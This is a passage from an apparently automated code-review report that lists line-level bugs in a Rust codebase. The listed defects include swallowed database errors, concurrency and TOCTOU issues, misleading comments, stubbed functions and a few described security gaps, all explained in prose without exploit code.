- [1478](src/company_os/extension_transport.rs:1478) **concurrency**: Racing `dispatch_invocation` (which can commit a DatabaseMutation/ExternalMutation/FinancialEffect/DestructiveEffect inside a transaction) against `cancel_rx.changed()` means a client-issued cancel that resolves first drops the dispatch future mid-flight and returns 'invocation cancelled' to the caller even if the und…

### `src/company_os/extension_trust.rs`

- [376](src/company_os/extension_trust.rs:376) **copy-paste**: `register_extension_tx` duplicates the same unwrap_or_default() weak-validation gap as `register_extension` (see the finding at line 464): a present-but-non-string extension_id/version/publisher silently becomes an empty string instead of being rejected, and this is the transaction-scoped variant used by governed HTTP…
- [464](src/company_os/extension_trust.rs:464) **swallowed-error**: The legacy/compat manifest path only checks that extension_id/version/publisher are *present* (line ~426-433) but not that they are strings; if a field is present with a non-string JSON value, `.as_str()` returns None and `.unwrap_or_default()` silently substitutes an empty string instead of rejecting the manifest as …

### `src/company_os/flywheel_context.rs`

- [315](src/company_os/flywheel_context.rs:315) **misleading**: The feature-level freshness is labeled "mixed" whenever ANY item is stale, even if every single item is stale (0% current); the test at line 853 confirms this by asserting freshness=="mixed" for a memory feature containing exactly one, fully-stale item. "mixed" wrongly implies a blend of current and stale content when…

### `src/company_os/goal_graph.rs`

- [349](src/company_os/goal_graph.rs:349) **logic-error**: edge_count is incremented once per depends_on entry even though the INSERT uses ON CONFLICT DO NOTHING; if an atom's depends_on list contains the same key twice, the DB silently drops the duplicate edge but edge_count still counts it, so the "edges" total returned to the caller and written into the authored_plan_mater…

### `src/company_os/hitl_scheduler.rs`

- [835](src/company_os/hitl_scheduler.rs:835) **logic-error**: `update_preference` (PUT /api/company/hitl/preferences/:id) writes `body.risk_threshold` straight into the DB with no `.clamp(0.0, 1.0)`, unlike `set_preference` (POST, line 703) which clamps it; the column has no CHECK constraint. Since `should_pause`/`decide` always clamps `risk_score` into [0,1], a caller with only…

### `src/company_os/http_companies.rs`

- [1098](src/company_os/http_companies.rs:1098) **swallowed-error**: The paperclip_dris_synced governance-event insert error is discarded, so a failed audit write after a successful DRI sync leaves no ledger trace and gives the caller no indication the receipt did not persist, unlike record_http_companies_receipt_tx elsewhere in this file which propagates such errors with `?`.
- [2610](src/company_os/http_companies.rs:2610) **swallowed-error**: Any real error from bootstrap_company_skills during company creation (e.g. a filesystem read failure while walking the skills tree) is collapsed to "0 imported" in the create_company response, making a failed bootstrap indistinguishable from a legitimate no-op.
- [3757](src/company_os/http_companies.rs:3757) **swallowed-error**: A failed COUNT(DISTINCT task_id) query against spend_events is silently treated as "0 distinct tasks with spend," so cost_per_task_usd in this spend-visibility endpoint reports $0.00 on a query failure instead of surfacing the error, misrepresenting real spend-per-task economics.
- [3762](src/company_os/http_companies.rs:3762) **logic-error**: When there has been no spend in the trailing 7 days, projected_monthly_usd falls back to `total`, the entire all-time spend, instead of any monthly estimate — for a company with a long spend history this can report a number many times larger than any real monthly run rate, precisely in the idle-week case the fallback …
- [4012](src/company_os/http_companies.rs:4012) **logic-error**: spend_total_usd is month-to-date spend but tasks_closed_14d is a fixed 14-day window, so dividing one by the other mixes two non-comparable time ranges; the tasks_closed_14d<=0 branch compounds this by returning the raw month-to-date dollar total as if it were a "per operation" cost.

### `src/company_os/http_onboarding.rs`

- [946](src/company_os/http_onboarding.rs:946) **logic-error**: When the client supplies `slug` explicitly it is used verbatim (only the empty-string fallback to "company" is applied), bypassing the lowercase/alphanumeric/hyphen normalization the auto-derived path applies; `companies.slug` has only a UNIQUE constraint in the schema (no format CHECK), so an attacker-controlled slug…

### `src/company_os/http_ops.rs`

- [4524](src/company_os/http_ops.rs:4524) **logic-error**: Using `?` inside the per-job for-loop means one transient error aborts the whole batch of up to 20 due jobs for that tick; worse, a job whose work succeeded but whose 'mark done' write fails is left stuck at status='running' forever, since only status='pending' rows are ever re-selected on the next tick.
- [4652](src/company_os/http_ops.rs:4652) **swallowed-error**: Both the UPDATE marking an improvement run 'reverted' and the governance_events INSERT that records why are discarded with `let _ =` and zero logging, unlike the identical pattern a few lines above (4303-4327) which uses tracing::error! on failure. A failure here leaves a regressed run silently still 'promoted' with n…

### `src/company_os/http_tasks.rs`

- [2727](src/company_os/http_tasks.rs:2727) **logic-error**: create_task_tx clamps `priority` to [-1000, 1000] before insert (line 2581: `body.priority.unwrap_or(0).clamp(-1000, 1000)`), but patch_task_sla writes `body.priority` straight into the same column with no bound at all, so this endpoint can put the row into a state creation could never produce.

### `src/company_os/http_worker.rs`

- [106](src/company_os/http_worker.rs:106) **misleading**: worker_skill_admission_http_error() returns this fixed message for every code stripped from WORKER_SKILL_ADMISSION_REFUSAL_PREFIX, but the actual codes it has to handle include trace_skill_candidate_invalid, trace_skill_candidate_binding_required, worker_skill_tool_unsupported and worker_skill_tool_not_allowed (see li…
- [1616](src/company_os/http_worker.rs:1616) **misleading**: admit_handbook_revision_tx classifies the company_handbook_admit_revision() SQL function's failure into revoked/stale/lookup_failed purely by substring-matching the raised error's Display text. If that Postgres function's message wording ever changes, a legitimate business refusal (revoked/stale, HTTP 409) silently fa…
- [2701](src/company_os/http_worker.rs:2701) **logic-error**: settle_native_worker_run unconditionally refuses to settle a run whose persisted meta has no host_model_binding, but NativeWorkerExecutionEnvelope::validate() (lines 741-747) explicitly treats a null host_model_binding as valid for a v1 COMPATIBILITY_SCHEMA_V1 envelope. Any still-running run started under a legacy v1 …
- [2735](src/company_os/http_worker.rs:2735) **swallowed-error**: A negative or otherwise malformed prompt_tokens/completion_tokens/total_tokens value from a model receipt is silently clamped to 0 and still marked 'known' (has_*_tokens=true), turning a bad data point into a false zero in the terminal cost/usage receipt instead of excluding it. The cost_usd aggregation four lines bel…
- [5383](src/company_os/http_worker.rs:5383) **logic-error**: workflow_definition_refs is resolved fresh from the task's current capability_refs on every call (line 4944, unconditionally, not gated on resumed_envelope), so on a `resume_if_stale` dispatch the state-first-vs-current mode decision is derived from live task state rather than the frozen execution_envelope, unlike run…

### `src/company_os/http_worker/tests.rs`

- [3608](src/company_os/http_worker/tests.rs:3608) **concurrency**: HSM_COMPANY_CREDENTIALS_KEY / _KEY_ID are process-global env vars set at the top of this test and only unset by two manual std::env::remove_var calls at the very end (lines 3762-3763); the ~150 lines of `.expect(...)` calls in between all panic on failure, which skips the cleanup and leaves this test's specific key/ke…

### `src/company_os/http_worker/tests/personal_recovery_tests.rs`

- [8](src/company_os/http_worker/tests/personal_recovery_tests.rs:8) **concurrency**: Same pattern as tests.rs: HSM_COMPANY_CREDENTIALS_KEY/_KEY_ID are set at lines 8-15 and only removed by manual calls at lines 146-147, after ~130 lines of fallible `.expect(...)` assertions; a panic anywhere in between leaves the credential env vars set for later tests instead of being restored via the `RestoredEnvVar…

### `src/company_os/mcp_registry.rs`

- [687](src/company_os/mcp_registry.rs:687) **swallowed-error**: de_trust_registry_connector_tx already committed the UPDATE that flips trust_state to 'untrusted' (and possibly auth_state to 'error') in the same transaction, but if writing the corresponding governed receipt fails, the function only logs a warning and returns Ok(()), so the transaction still commits with a security-…
- [1250](src/company_os/mcp_registry.rs:1250) **misleading**: patch_registry_connector recomputes source_digest with a raw-SQL concat_ws formula over (connector_key, transport, endpoint_url, command, args), which is a completely different hash construction from the canonical Rust source_descriptor_digest() (JSON of registry_name/source_version/transport/endpoint_url/command/args…

### `src/company_os/memory_engine.rs`

- [689](src/company_os/memory_engine.rs:689) **logic-error**: strip_html_tags treats every '<' as opening a tag with no way to recover except a later literal '>': real-world/malformed HTML containing an unescaped '<' in visible text (common, e.g. "a<b" in inline script/math text) latches in_tag=true and silently drops all subsequent page content as if it were inside a tag until …

### `src/company_os/models_api.rs`

- [108](src/company_os/models_api.rs:108) **misleading**: The doc comment says this endpoint "may probe the operator-supplied provider/model so the settings UI can report whether credentials work", but `provider` is only validated and echoed back (line 146) — it is never passed into `LlmClient::new()`/`chat()` (line 127/143), which selects among all env-configured providers …

### `src/company_os/operator_turn_routing.rs`

- [701](src/company_os/operator_turn_routing.rs:701) **dead-code**: `coding` is `!pure_answer && looks_like_coding_tool_intent(text)` and `execution`'s second disjunct is that same predicate, so coding=true always forces execution=true, which means the branch above (`signals.execution || ...`) always wins first and this `actionable && coding` arm (reason "actionable_coding_work") can …

### `src/company_os/otel_projection.rs`

- [550](src/company_os/otel_projection.rs:550) **logic-error**: tool_key falls back to the row's tool_name when call_id is absent, so two concurrent tool_start events for the same tool without call_ids collide on the same pending_tools HashMap key and the second insert silently overwrites the first entry's start time/seq. Whichever tool_complete/tool_error arrives first then pairs…

### `src/company_os/pack_registry.rs`

- [729](src/company_os/pack_registry.rs:729) **logic-error**: normalized_words only folds lowercase accented letters (à, é, ç, ...) to their ASCII base; an uppercase accented character (É, À, Ç, ...) hits the `other` arm, then fails is_ascii_alphanumeric in the next step and is dropped as a space instead of being folded. This silently degrades task_domain_words/task_context_word…

### `src/company_os/paperclip_parity.rs`

- [517](src/company_os/paperclip_parity.rs:517) **swallowed-error**: The UPDATE that links `company_external_adapter_installs.migrated_agent_id` back to the migrated agent inside the same transaction discards its Result with `.ok()`; a failure here is never surfaced, silently losing the install↔agent linkage that verify_adapter later reads to decide `migrated_agent_id`/`registered`, in…
- [607](src/company_os/paperclip_parity.rs:607) **logic-error**: verify_adapter hardcodes `registered: true` unconditionally, even when `migrated_agent_id` is `None` (adapter never migrated to an agent, e.g. because migrate_agent was never called or its linkage update at line 517 silently failed), so the endpoint whose whole purpose (RECEIPT_INSTALL_VERIFY) is to confirm install→re…

### `src/company_os/region_runtime.rs`

- [517](src/company_os/region_runtime.rs:517) **swallowed-error**: The Drop impl's own comment claims this retires the supervision task 'so dropping a test/caller cannot leave an upstream worker thread behind', but the Result of retire_current_region (which can fail, e.g. on a drain timeout) is discarded, so a failed drain silently leaves the guarantee unmet with no log or signal.

### `src/company_os/replanner.rs`

- [560](src/company_os/replanner.rs:560) **logic-error**: recovery_execution_error_is_terminal only treats Protocol/RowNotFound and SQLSTATE 22/23 Database errors as terminal; every other sqlx::Error variant (Decode, ColumnNotFound, TypeNotFound, Configuration, etc.) falls through to false (transient) even though these indicate a genuine code/schema bug that retrying can nev…

### `src/company_os/review_artifacts.rs`

- [919](src/company_os/review_artifacts.rs:919) **logic-error**: revise_review_artifact_annotation_http's error-to-status mapping (lines 906-923) has no `message.contains("reconciliation required")` branch, unlike the equivalent create (line 810), submit (line 992) and deliver (line 1127) handlers. A revision refused because the backing capability was revoked or expired therefore f…

### `src/company_os/rlm_repl.rs`

- [1276](src/company_os/rlm_repl.rs:1276) **dead-code**: Nothing in execute_rlm_step_loop ever sets run_status to the literal "waiting" — the only place that observes an interaction (exec.status == "waiting_for_interaction", line ~1242) immediately converts it to run_status = "error" and breaks. So this comparison is always false, the "waiting" arm of classify_rlm_terminal …

### `src/company_os/run_capability_actions.rs`

- [1129](src/company_os/run_capability_actions.rs:1129) **logic-error**: Unlike the eligible-action path a few lines below (the `existing` governance_events lookup at lines 1167-1227, which detects a prior decision for the same action_id and returns an idempotent replay), this ineligible/denied branch always inserts a brand-new `run_capability_action_denied` receipt on every call, so a cal…

### `src/company_os/run_capability_grant.rs`

- [36](src/company_os/run_capability_grant.rs:36) **concurrency**: The preceding `symlink_metadata`/`is_symlink()` check (lines 31-35) validates the path, but the file is then reopened by the same path here rather than read from an already-checked handle; an attacker able to write into the key file's directory can swap it for a symlink between the two calls (TOCTOU), defeating the ex…

### `src/company_os/run_fork_execution.rs`

- [987](src/company_os/run_fork_execution.rs:987) **logic-error**: This call site feeds `existing.branch_task_id` as the `branch_task_id` argument to validate_intent, and validate_intent (line 838) checks `intent.branch_task_id != branch_task_id` where `intent` is that same `existing` row, so the comparison is always false and can never fire. Every other argument at this call site (f…

### `src/company_os/runtime_console.rs`

- [307](src/company_os/runtime_console.rs:307) **swallowed-error**: In the runtime health/operator console endpoint, a failed daemon-status query (and likewise the queue_counts, failures, and task_errors queries a few lines below) is silently converted into an empty list via unwrap_or_default(), so a genuine DB error looks identical to "no daemons/queues/errors" on a dashboard whose e…

### `src/company_os/runtime_policy_activation.rs`

- [691](src/company_os/runtime_policy_activation.rs:691) **security**: This query only selects the review receipt's id; activate_runtime_policy_delta never extracts or validates the receipt's reviewer_principal_id against proposer_principal_id or verifier_principal_id, and never checks the activating actor against either, so activation adds no defense-in-depth against the self-review gap…

### `src/company_os/scenario_lab/economics_conversation.rs`

- [543](src/company_os/scenario_lab/economics_conversation.rs:543) **logic-error**: normalize_sensitivity validates point.axis_value but discards the parsed FixedDecimal instead of writing back its canonical_string(), unlike value_override.decimal two lines below in the same loop which is explicitly rewritten to its canonical form. A non-canonical axis_value (e.g. "1.0", "+5", "01") therefore survive…

### `src/company_os/self_improvement.rs`

- [1860](src/company_os/self_improvement.rs:1860) **swallowed-error**: This UPDATE is meant to record `artifact_error` diagnostics on the same transaction whose immediately-preceding statement (inside `persist_apply_artifacts_tx`) just failed; when that failure was an actual SQL error, Postgres leaves the transaction aborted, so this best-effort write silently no-ops via `let _ =` and th…
- [2080](src/company_os/self_improvement.rs:2080) **logic-error**: `repeat_classes` (line 2027) counts the number of distinct failure classes that recurred more than once in the window, while `total_failures` counts all failure events; dividing a class-count by an event-count is a unit mismatch, not an actual repeat rate. The result is surfaced verbatim to the Console UI as "Repeat f…
- [2230](src/company_os/self_improvement.rs:2230) **concurrency**: This SELECT gates on `a.effectiveness_checked_at IS NULL` with no row lock, unlike sibling queries in this same file that explicitly take `FOR UPDATE`/`FOR SHARE` for the same kind of TOCTOU risk (e.g. `apply_proposal_core`'s `FOR UPDATE OF p`); two concurrent calls to check-effectiveness for the same `apply_id` (e.g.…

### `src/company_os/sentinel.rs`

- [1030](src/company_os/sentinel.rs:1030) **misleading**: This doc comment (and the identical boilerplate on handle_pattern_detected_tx, handle_pattern_resolved_tx, handle_policy_changed_tx, and handle_bandit_status_tx) claims a non-`_tx` pool-wrapper function 'remains' so callers are unchanged, but no such function exists anywhere in this file — only the `_tx` variants are …

### `src/company_os/tool_catalog.rs`

- [2116](src/company_os/tool_catalog.rs:2116) **logic-error**: If a company already has a `company_tool_sources` row literally named `hsm_native` with a different `kind` or without `config->>'system_owned'='true'` (a name any caller of `create_tool_source` can pick), the `ON CONFLICT ... WHERE` guard is not satisfied, so the UPDATE is skipped, RETURNING yields zero rows, and the …

### `src/company_os/tool_catalog/reconciliation.rs`

- [212](src/company_os/tool_catalog/reconciliation.rs:212) **security**: `descriptor` is `meta.reconciliation` cloned as an arbitrary `Value`; every other shape violation in this function returns a JSON `CONFLICT` error, but if `reconciliation` is present and non-null yet not a JSON object (e.g. a string, number or array), `serde_json::Value`'s `IndexMut` panics instead of erroring, crashi…

### `src/company_os/trace2skill_bridge.rs`

- [133](src/company_os/trace2skill_bridge.rs:133) **copy-paste**: Unlike the parallel pnpm branch on the next line (`text.contains("pnpm") && text.contains("missing")`), this disjunct fires on the mere presence of "npm ERR!" with no `&& contains("missing")` guard, so any npm failure (network error, 403, peer-dep conflict, permission denied, etc.) gets mislabeled "missing_script". Th…

### `src/company_os/trace_router.rs`

- [588](src/company_os/trace_router.rs:588) **swallowed-error**: This catch-all in route_worker_path treats a genuine database error from active_router_policy identically to "no active policy configured": it silently falls back to the empty/unlearned policy with no logging. Unlike log_decision and mirror_decision_on_trace elsewhere in this same file, which log a warning on DB failu…
- [969](src/company_os/trace_router.rs:969) **swallowed-error**: write_trace_export_file discards any error from the final BufWriter flush and still returns the full row count as if every line were durably written. Since small buffered writes may not touch the OS until this flush, a disk error here (e.g. ENOSPC) would make the caller record a successful export with an actually trun…
- [1157](src/company_os/trace_router.rs:1157) **concurrency**: This synchronous poll-and-sleep loop runs directly inside the async fn train_and_propose_from_export, which is invoked from the async automation-job handler (run_trace_router_train_job in http_ops.rs) without tokio::task::spawn_blocking. A single stuck or slow training run can therefore occupy a Tokio worker thread fo…
- [1974](src/company_os/trace_router.rs:1974) **security**: post_export_traces writes a JSONL export of up to 5000 traces' full context_snapshot to local disk before admission.require_company and the SCOPE_TRACE_PROMOTION authority revalidation (lines 1978-1991) run. If that later revalidation fails (e.g. the token lacks the trace-promotion scope), the request errors out but t…

### `src/company_os/trigger_delivery.rs`

- [396](src/company_os/trigger_delivery.rs:396) **swallowed-error**: This UPDATE resets the interval gate used by interval_due() and its error is discarded. If it fails (e.g. a transient DB hiccup right after the task-creation commit), last_delivered_at never advances, so every subsequent poll/schedule tick will again consider the subscription due and create another duplicate task, wit…

### `src/company_os/validation_broker.rs`

- [683](src/company_os/validation_broker.rs:683) **misleading**: When `terminal_state` is not one of "failed"/"cancelled"/"timed_out" (a plain input-validation failure), the function returns `ValidationClaimError::AttemptNotRunning`, whose doc comment says it means 'the attempt is not in `running` state under this claim generation' — an unrelated coordination-fencing condition also…

### `src/company_os/vcs_backend.rs`

- [297](src/company_os/vcs_backend.rs:297) **dead-code**: GitBackend, JujutsuBackend, the VcsBackend trait, and every function that backs them (create_linked_workspace_governed[_with_fault], create_linked_workspace_internal, inspect, inspect_linked, configure_sparse_checkout, run_isolated_git_command*, run_isolated_jj_command*, and the whole macOS sandbox-exec/atomic-swap/qu…

### `src/company_os/vcs_broker.rs`

- [319](src/company_os/vcs_broker.rs:319) **misleading**: The client-visible error class (which `vcs_rewind.rs` maps to distinct HTTP status codes) is derived by substring-matching wording owned by unrelated files, including a `RAISE EXCEPTION` string in a SQL migration; only the `backend_unavailable` branch has a test in this file, so a routine rewording of any of the other…
- [1286](src/company_os/vcs_broker.rs:1286) **concurrency**: This advisory lock is held via an open `sqlx::Transaction` for the entire remainder of `provision_workspace` (import, `git`/`jj` subprocess execution bounded only by the 30s `VCS_BROKER_COMMAND_TIMEOUT`, then several more independent pool round-trips for the publication ledger), pinning one pool connection idle-in-tra…

### `src/company_os/vcs_broker/workspace_clone/linux_reflink.rs`

- [114](src/company_os/vcs_broker/workspace_clone/linux_reflink.rs:114) **swallowed-error**: On a hard FICLONE failure this discards any error from removing the partially-materialized destination, unlike the sibling apple_clonefile.rs (lines 149-154) which composes the cleanup failure into the returned message. If remove_dir_all fails here, the caller has no idea the staged directory survives, and a retry wil…

### `src/company_os/work_package_api.rs`

- [2751](src/company_os/work_package_api.rs:2751) **misleading**: Any sqlx::Error surfaced from register_signing_key_tx is unconditionally mapped to HTTP 409 Conflict (line 2752) instead of the 500-style db_err used elsewhere in this file, so a genuine database/connectivity failure during signing-key registration would be reported to the caller as a business-logic conflict rather th…

### `src/company_os/workflow_economics/pilot_metrics.rs`

- [270](src/company_os/workflow_economics/pilot_metrics.rs:270) **logic-error**: The human_interventions subquery is correlated on t.task_id, not t.run_id, so when a task has multiple runs in the window (retries/recoveries, which this same module's evidence.rs models explicitly), every one of that task's run-rows gets the identical full approval count; AVG(human_interventions) over the arm then ov…
- [281](src/company_os/workflow_economics/pilot_metrics.rs:281) **logic-error**: Like the human_interventions join above, recovery_seconds is correlated on the run's task_id rather than the run itself, so a task with several runs in the window (e.g. after a recovery/retry) has the same recovery duration replicated onto each of that task's rows, biasing the arm's mean_recovery_seconds toward tasks …

### `src/company_os/workflow_economics/sensitivity.rs`

- [287](src/company_os/workflow_economics/sensitivity.rs:287) **logic-error**: Every SensitivityCell (and the EvidenceCompletenessBelowPolicy check inside evaluate_failures, line 278) reuses `base_assessment.completeness`, computed once from the un-overridden `request.contract` before the loop, instead of validating the per-cell `contract` that `apply_coordinates` just mutated with OperatorSuppl…
- [601](src/company_os/workflow_economics/sensitivity.rs:601) **logic-error**: Unlike every other check in evaluate_failures (ContributionNonPositive, MarginBelowTarget, PaybackBeyondTarget all treat a missing output as `is_none_or(...)` -> a soft failure flag), a missing WorkflowVolume or ActiveHumanReviewSecondsPerWorkflow input here propagates a hard `Err` via `?`, aborting the entire sensiti…

### `src/company_os/workflow_frame_operations.rs`

- [507](src/company_os/workflow_frame_operations.rs:507) **misleading**: When exactly one of the two compared frames has a rewind_content_digest and the other does not, this marks the whole diff 'changed': true purely from that availability asymmetry, while the paired "workspace" object built two lines above reports "available": false and "changed": Value::Null for that identical compariso…
- [781](src/company_os/workflow_frame_operations.rs:781) **logic-error**: Parallel children get distinct node_order values assigned purely by document order at compile time (crates/company-os-core/src/workflow_frame.rs plan_node), not by actual concurrent execution order, yet this query (and the paired 'subsequent' query using node_order>$3) treats a lower-node_order sibling as part of the …

### `src/company_os/workflow_frames.rs`

- [1150](src/company_os/workflow_frames.rs:1150) **copy-paste**: This omits Postgres code 23505 (unique_violation), which the near-identical database_error function in workflow_frame_operations.rs (same crate, same pattern) maps to 409 Conflict. company_workflow_frames has multiple unique indexes (company_workflow_frames_root_identity_idx, _child_identity_idx, and a UNIQUE(company_…

### `src/company_os/workflow_state.rs`

- [409](src/company_os/workflow_state.rs:409) **swallowed-error**: A failed query for a workflow's transition_history is silently converted into an empty Vec via unwrap_or_default(), so a real DB error and "this workflow simply has no transitions yet" are indistinguishable to the caller, who gets a 200 OK with misleadingly empty history.
- [554](src/company_os/workflow_state.rs:554) **swallowed-error**: The INSERT into company_workflow_transitions is discarded with `let _ =` and no `.map_err(...)?`, unlike every other query in this same handler and unlike the record_governed_receipt_tx call directly below it. A failure to persist the transition record (this module's own doc comment frames the transition history as th…
- [642](src/company_os/workflow_state.rs:642) **logic-error**: held_by is written unconditionally from the request body while the sibling field on the same row, awaiting, uses COALESCE($4, awaiting) to preserve its current value when omitted (the same pattern transition_workflow uses for held_by itself, at line 524). Because AssignBody's held_by is #[serde(default)] Option<String…

### `src/company_os/workspace_catalog.rs`

- [1993](src/company_os/workspace_catalog.rs:1993) **logic-error**: max_body_bytes/emitted_body_bytes/remain are all byte budgets (compared against skill.body.len(), which is a byte count), but the truncation itself takes `remain` characters via .chars().take(remain), not bytes. For skill bodies with multi-byte UTF-8 text (accented French, emoji, etc.) this can emit up to ~4x the inte…
- [3600](src/company_os/workspace_catalog.rs:3600) **logic-error**: unwrap_or (not unwrap_or_else) eagerly evaluates and awaits inferred_profile_row on every call regardless of whether fetch_optional returned Some, so this endpoint runs two extra queries even when a company_profiles row already exists. Worse, if inferred_profile_row itself errors (e.g. the companies row is momentarily…
- [4515](src/company_os/workspace_catalog.rs:4515) **copy-paste**: Identical bug to get_workflow_packs (workspace_catalog.rs:3600), copy-pasted into get_operator_inbox: unwrap_or unconditionally awaits the fallback query, always paying for two extra DB round-trips and letting a transient error in the fallback override an already-successful profile fetch.

### `src/company_os/workspace_files.rs`

- [957](src/company_os/workspace_files.rs:957) **logic-error**: The entire file is read into memory before its size is checked against MAX_READ_BYTES (line 963), so an oversized file is fully buffered in memory before being rejected, defeating the point of the limit. The sibling get_workspace_file_raw handler checks metadata length before reading and does not have this gap.

### `src/company_os/workspace_hashline.rs`

- [980](src/company_os/workspace_hashline.rs:980) **logic-error**: This is the receipt write for the 'old string not found' refusal in governed_edit_locked; unlike every other refusal receipt in this module (which use `.await.ok()`), it uses `?`, so a transient governance-insert failure replaces the substantive 'old string not found' error with an opaque DB error. That masked message…

### `src/company_os/workspace_lease.rs`

- [608](src/company_os/workspace_lease.rs:608) **concurrency**: ownership_tx, which holds a per-workspace pg_advisory_xact_lock acquired at line 577, stays open across this call and the subsequent deprovision call (line 616) before finally committing at line 631; both calls perform external VCS/filesystem I/O via the broker on a separate pool connection. This holds the advisory lo…

### `src/consensus.rs`

- [228](src/consensus.rs:228) **logic-error**: total_observations() always subtracts a hardcoded 2.0 (the Default prior alpha=1,beta=1), but BayesianConfidence::new lets callers seed stronger priors (src/skill.rs uses (2.0,1.0), (1.5,1.0) and (3.0,1.0)); for those skills real observations are overcounted, so is_confident() (gating skill evolution at src/skill.rs:1…

### `src/council/llm_deliberation.rs`

- [141](src/council/llm_deliberation.rs:141) **stub-or-fake**: ArgumentCache::stats(), documented as 'Get cache statistics', unconditionally returns hits=0, misses=0, evictions=0 regardless of actual cache activity, so any caller using it for monitoring is silently fed fake zeros.
- [545](src/council/llm_deliberation.rs:545) **misleading**: The rebuttal's recorded Stance is derived purely from a fixed lookup on the opponent's stance, not from the LLM's actually generated rebuttal text (only content is parsed via extract_argument_text), so the stored Stance can directly contradict what the argument text says.

### `src/council/mod.rs`

- [435](src/council/mod.rs:435) **misleading**: The comment claims the code infers status from state, but it returns a hardcoded InProgress{step:"ralph_loop", progress_pct:0.5} every time regardless of actual iteration/verdict, so callers polling status() during a Ralph run always see a stuck 50% progress bar.

### `src/council/orchestrate.rs`

- [95](src/council/orchestrate.rs:95) **misleading**: OrchestratorCouncil::evaluate() unconditionally decides Decision::Approve with a hardcoded confidence of 0.85 for every proposal — there is no path by which orchestrate mode can Reject or Defer, contrary to the module's framing as a council 'evaluation'.
- [121](src/council/orchestrate.rs:121) **logic-error**: If members is empty, both max_by chains resolve to None, but unwrap_or's argument is evaluated eagerly, so members[0] is indexed regardless and panics on an empty council instead of returning a graceful error.

### `src/council/ralph.rs`

- [394](src/council/ralph.rs:394) **logic-error**: claimed_complete is set to true if the worker's free-text response merely mentions the string 'work-complete.txt' anywhere, even in a negative sentence like 'I did not create work-complete.txt because the task isn't finished', causing a false completion signal.

### `src/credential_broker.rs`

- [78](src/credential_broker.rs:78) **dead-code**: credential_broker.rs, credential_vault.rs, and credential_verifier.rs form a complete second implementation of the vault/broker/verifier subsystem that is declared pub in lib.rs but has zero callers anywhere in src/ or crates/; the actual hsm_creds CLI binary uses the parallel creds::broker/vault/verifier modules excl…

### `src/creds/broker.rs`

- [96](src/creds/broker.rs:96) **logic-error**: to_env_var_name() maps any non-alphanumeric character to '_', so distinct credential names like 'openai.key' and 'openai_key' collide on the same env var name; inject() then silently lets the later credential's value overwrite the earlier one in the returned map with no error or warning.

### `src/creds/vault.rs`

- [245](src/creds/vault.rs:245) **stub-or-fake**: The doc comment at lines 237-238 claims redact_source 'is recorded in the stats for audit purposes', but ImportStats has no field for it and the value is simply discarded, so no audit trail of the redaction intent actually exists.

### `src/cypher_parser.rs`

- [174](src/cypher_parser.rs:174) **logic-error**: parse_return classifies the RETURN target as a Relationship purely because its variable name starts with the letter 'r', so any node variable named e.g. "root", "result", or "r2" is misclassified as a relationship even though the MATCH clause identified it as a node pattern.

### `src/dks/mod.rs`

- [141](src/dks/mod.rs:141) **misleading**: The comment claims decay counts are "tracked internally", but Population::decay() returns () and never records how many entities it removed, so this field is hardcoded to 0 on every tick regardless of how many entities actually decayed that generation — callers reading DKSTickResult.decayed_entities get a permanently …

### `src/dks/multifractal.rs`

- [67](src/dks/multifractal.rs:67) **logic-error**: q_values includes q = 1.0 exactly ((-20..=20).map(|q| q/4.0) hits q=4/4=1.0), making this a division by zero; finite_score() silently converts the resulting NaN to 0.0, so the generalized/information dimension D(1) point in the multifractal spectrum is always reported as 0 instead of a meaningful value, with no error …

### `src/dks/stigmergic_entity.rs`

- [379](src/dks/stigmergic_entity.rs:379) **stub-or-fake**: establish_cooperation and reinforce_cooperation are permanent no-op stubs that always return None, so the Exploiting cognitive state's cooperation branch and the entire Cooperating state never produce any action despite StigmergicAction and StigmergicEdgeType::Cooperation existing as if this were implemented.
- [684](src/dks/stigmergic_entity.rs:684) **stub-or-fake**: StigmergicDKS::tick computes a coherence_bonus per entity under the comment "Update entity energy based on coherence (stigmergic reward)" but then discards it and never touches the entity (the loop variable is even named `_entity`), so the coherence_influence field documented as a "World coherence influence factor" ha…

### `src/dream/crystallize.rs`

- [110](src/dream/crystallize.rs:110) **logic-error**: sequence_overlap divides matches by min_len only, so a short trace_sequence that matches just the first few steps of a much longer, otherwise-unrelated motif scores 1.0 overlap; find_matching_pattern then merges/reinforces the short motif into that longer, semantically different pattern because it never penalizes the …

### `src/dspy.rs`

- [657](src/dspy.rs:657) **logic-error**: Byte-index slicing on a &str panics if byte 497 is not a UTF-8 char boundary; trace.input_question is stored user/LLM text that can contain multi-byte characters, so this can panic instead of truncating (gated behind the legacy-roodb feature, so only reachable when that feature is compiled in).

### `src/email/memory.rs`

- [58](src/email/memory.rs:58) **stub-or-fake**: "semantic_search"/generate_embedding produce a per-byte value histogram (byte % 384 bucket, normalized), which has no relationship to word meaning; two semantically unrelated emails with similar byte-value distributions score as similar while true paraphrases/synonyms score as unrelated, so the advertised semantic sea…

### `src/email/responder.rs`

- [5](src/email/responder.rs:5) **misleading**: The doc comment (and module comment "Smart response generation") claims LLM-based generation, but generate_response/quick_reply only pick from 4 hardcoded string templates via substring matching (select_template) — there is no LLM call anywhere in this file, so the documented behavior does not match what ships.

### `src/embed_cache.rs`

- [106](src/embed_cache.rs:106) **logic-error**: save_to_disk stores the hex string of the cache key as the "text" field (line 118, since original text isn't recoverable), but load_from_disk re-hashes that hex string through key_for() instead of parsing it back to the original u64 key; every reloaded entry lands under a key that get(original_text) can never compute,…

### `src/embedded_graph_store.rs`

- [301](src/embedded_graph_store.rs:301) **concurrency**: StoreLock::acquire is a check-then-write (TOCTOU) rather than an atomic exclusive create (e.g. OpenOptions::create_new); two concurrent save_world calls can both pass the exists() check before either writes the lock file, defeating the mutual-exclusion the lock exists to provide.

### `src/embedding_index.rs`

- [129](src/embedding_index.rs:129) **misleading**: `lsh_search` takes a `_threshold: f32` parameter (line 110) that its caller `fast_search` forwards from the user, but the parameter is never used — the similarity cutoff is hardcoded to 0.5, so any threshold the caller passes has zero effect. The function is also not actually LSH: it just takes the first 500 items in …

### `src/eval/memory_graph.rs`

- [1154](src/eval/memory_graph.rs:1154) **misleading**: The doc comment on `MemoryDiff::superseded_facts` (line 118) says it holds 'facts that were superseded' after the checkpoint, but this code pushes the NEWER fact (the one that HAS a `supersedes_fact_id`, i.e. the fact doing the superseding) into that bucket, not the older fact that got superseded. Any caller of `entit…

### `src/eval/runner.rs`

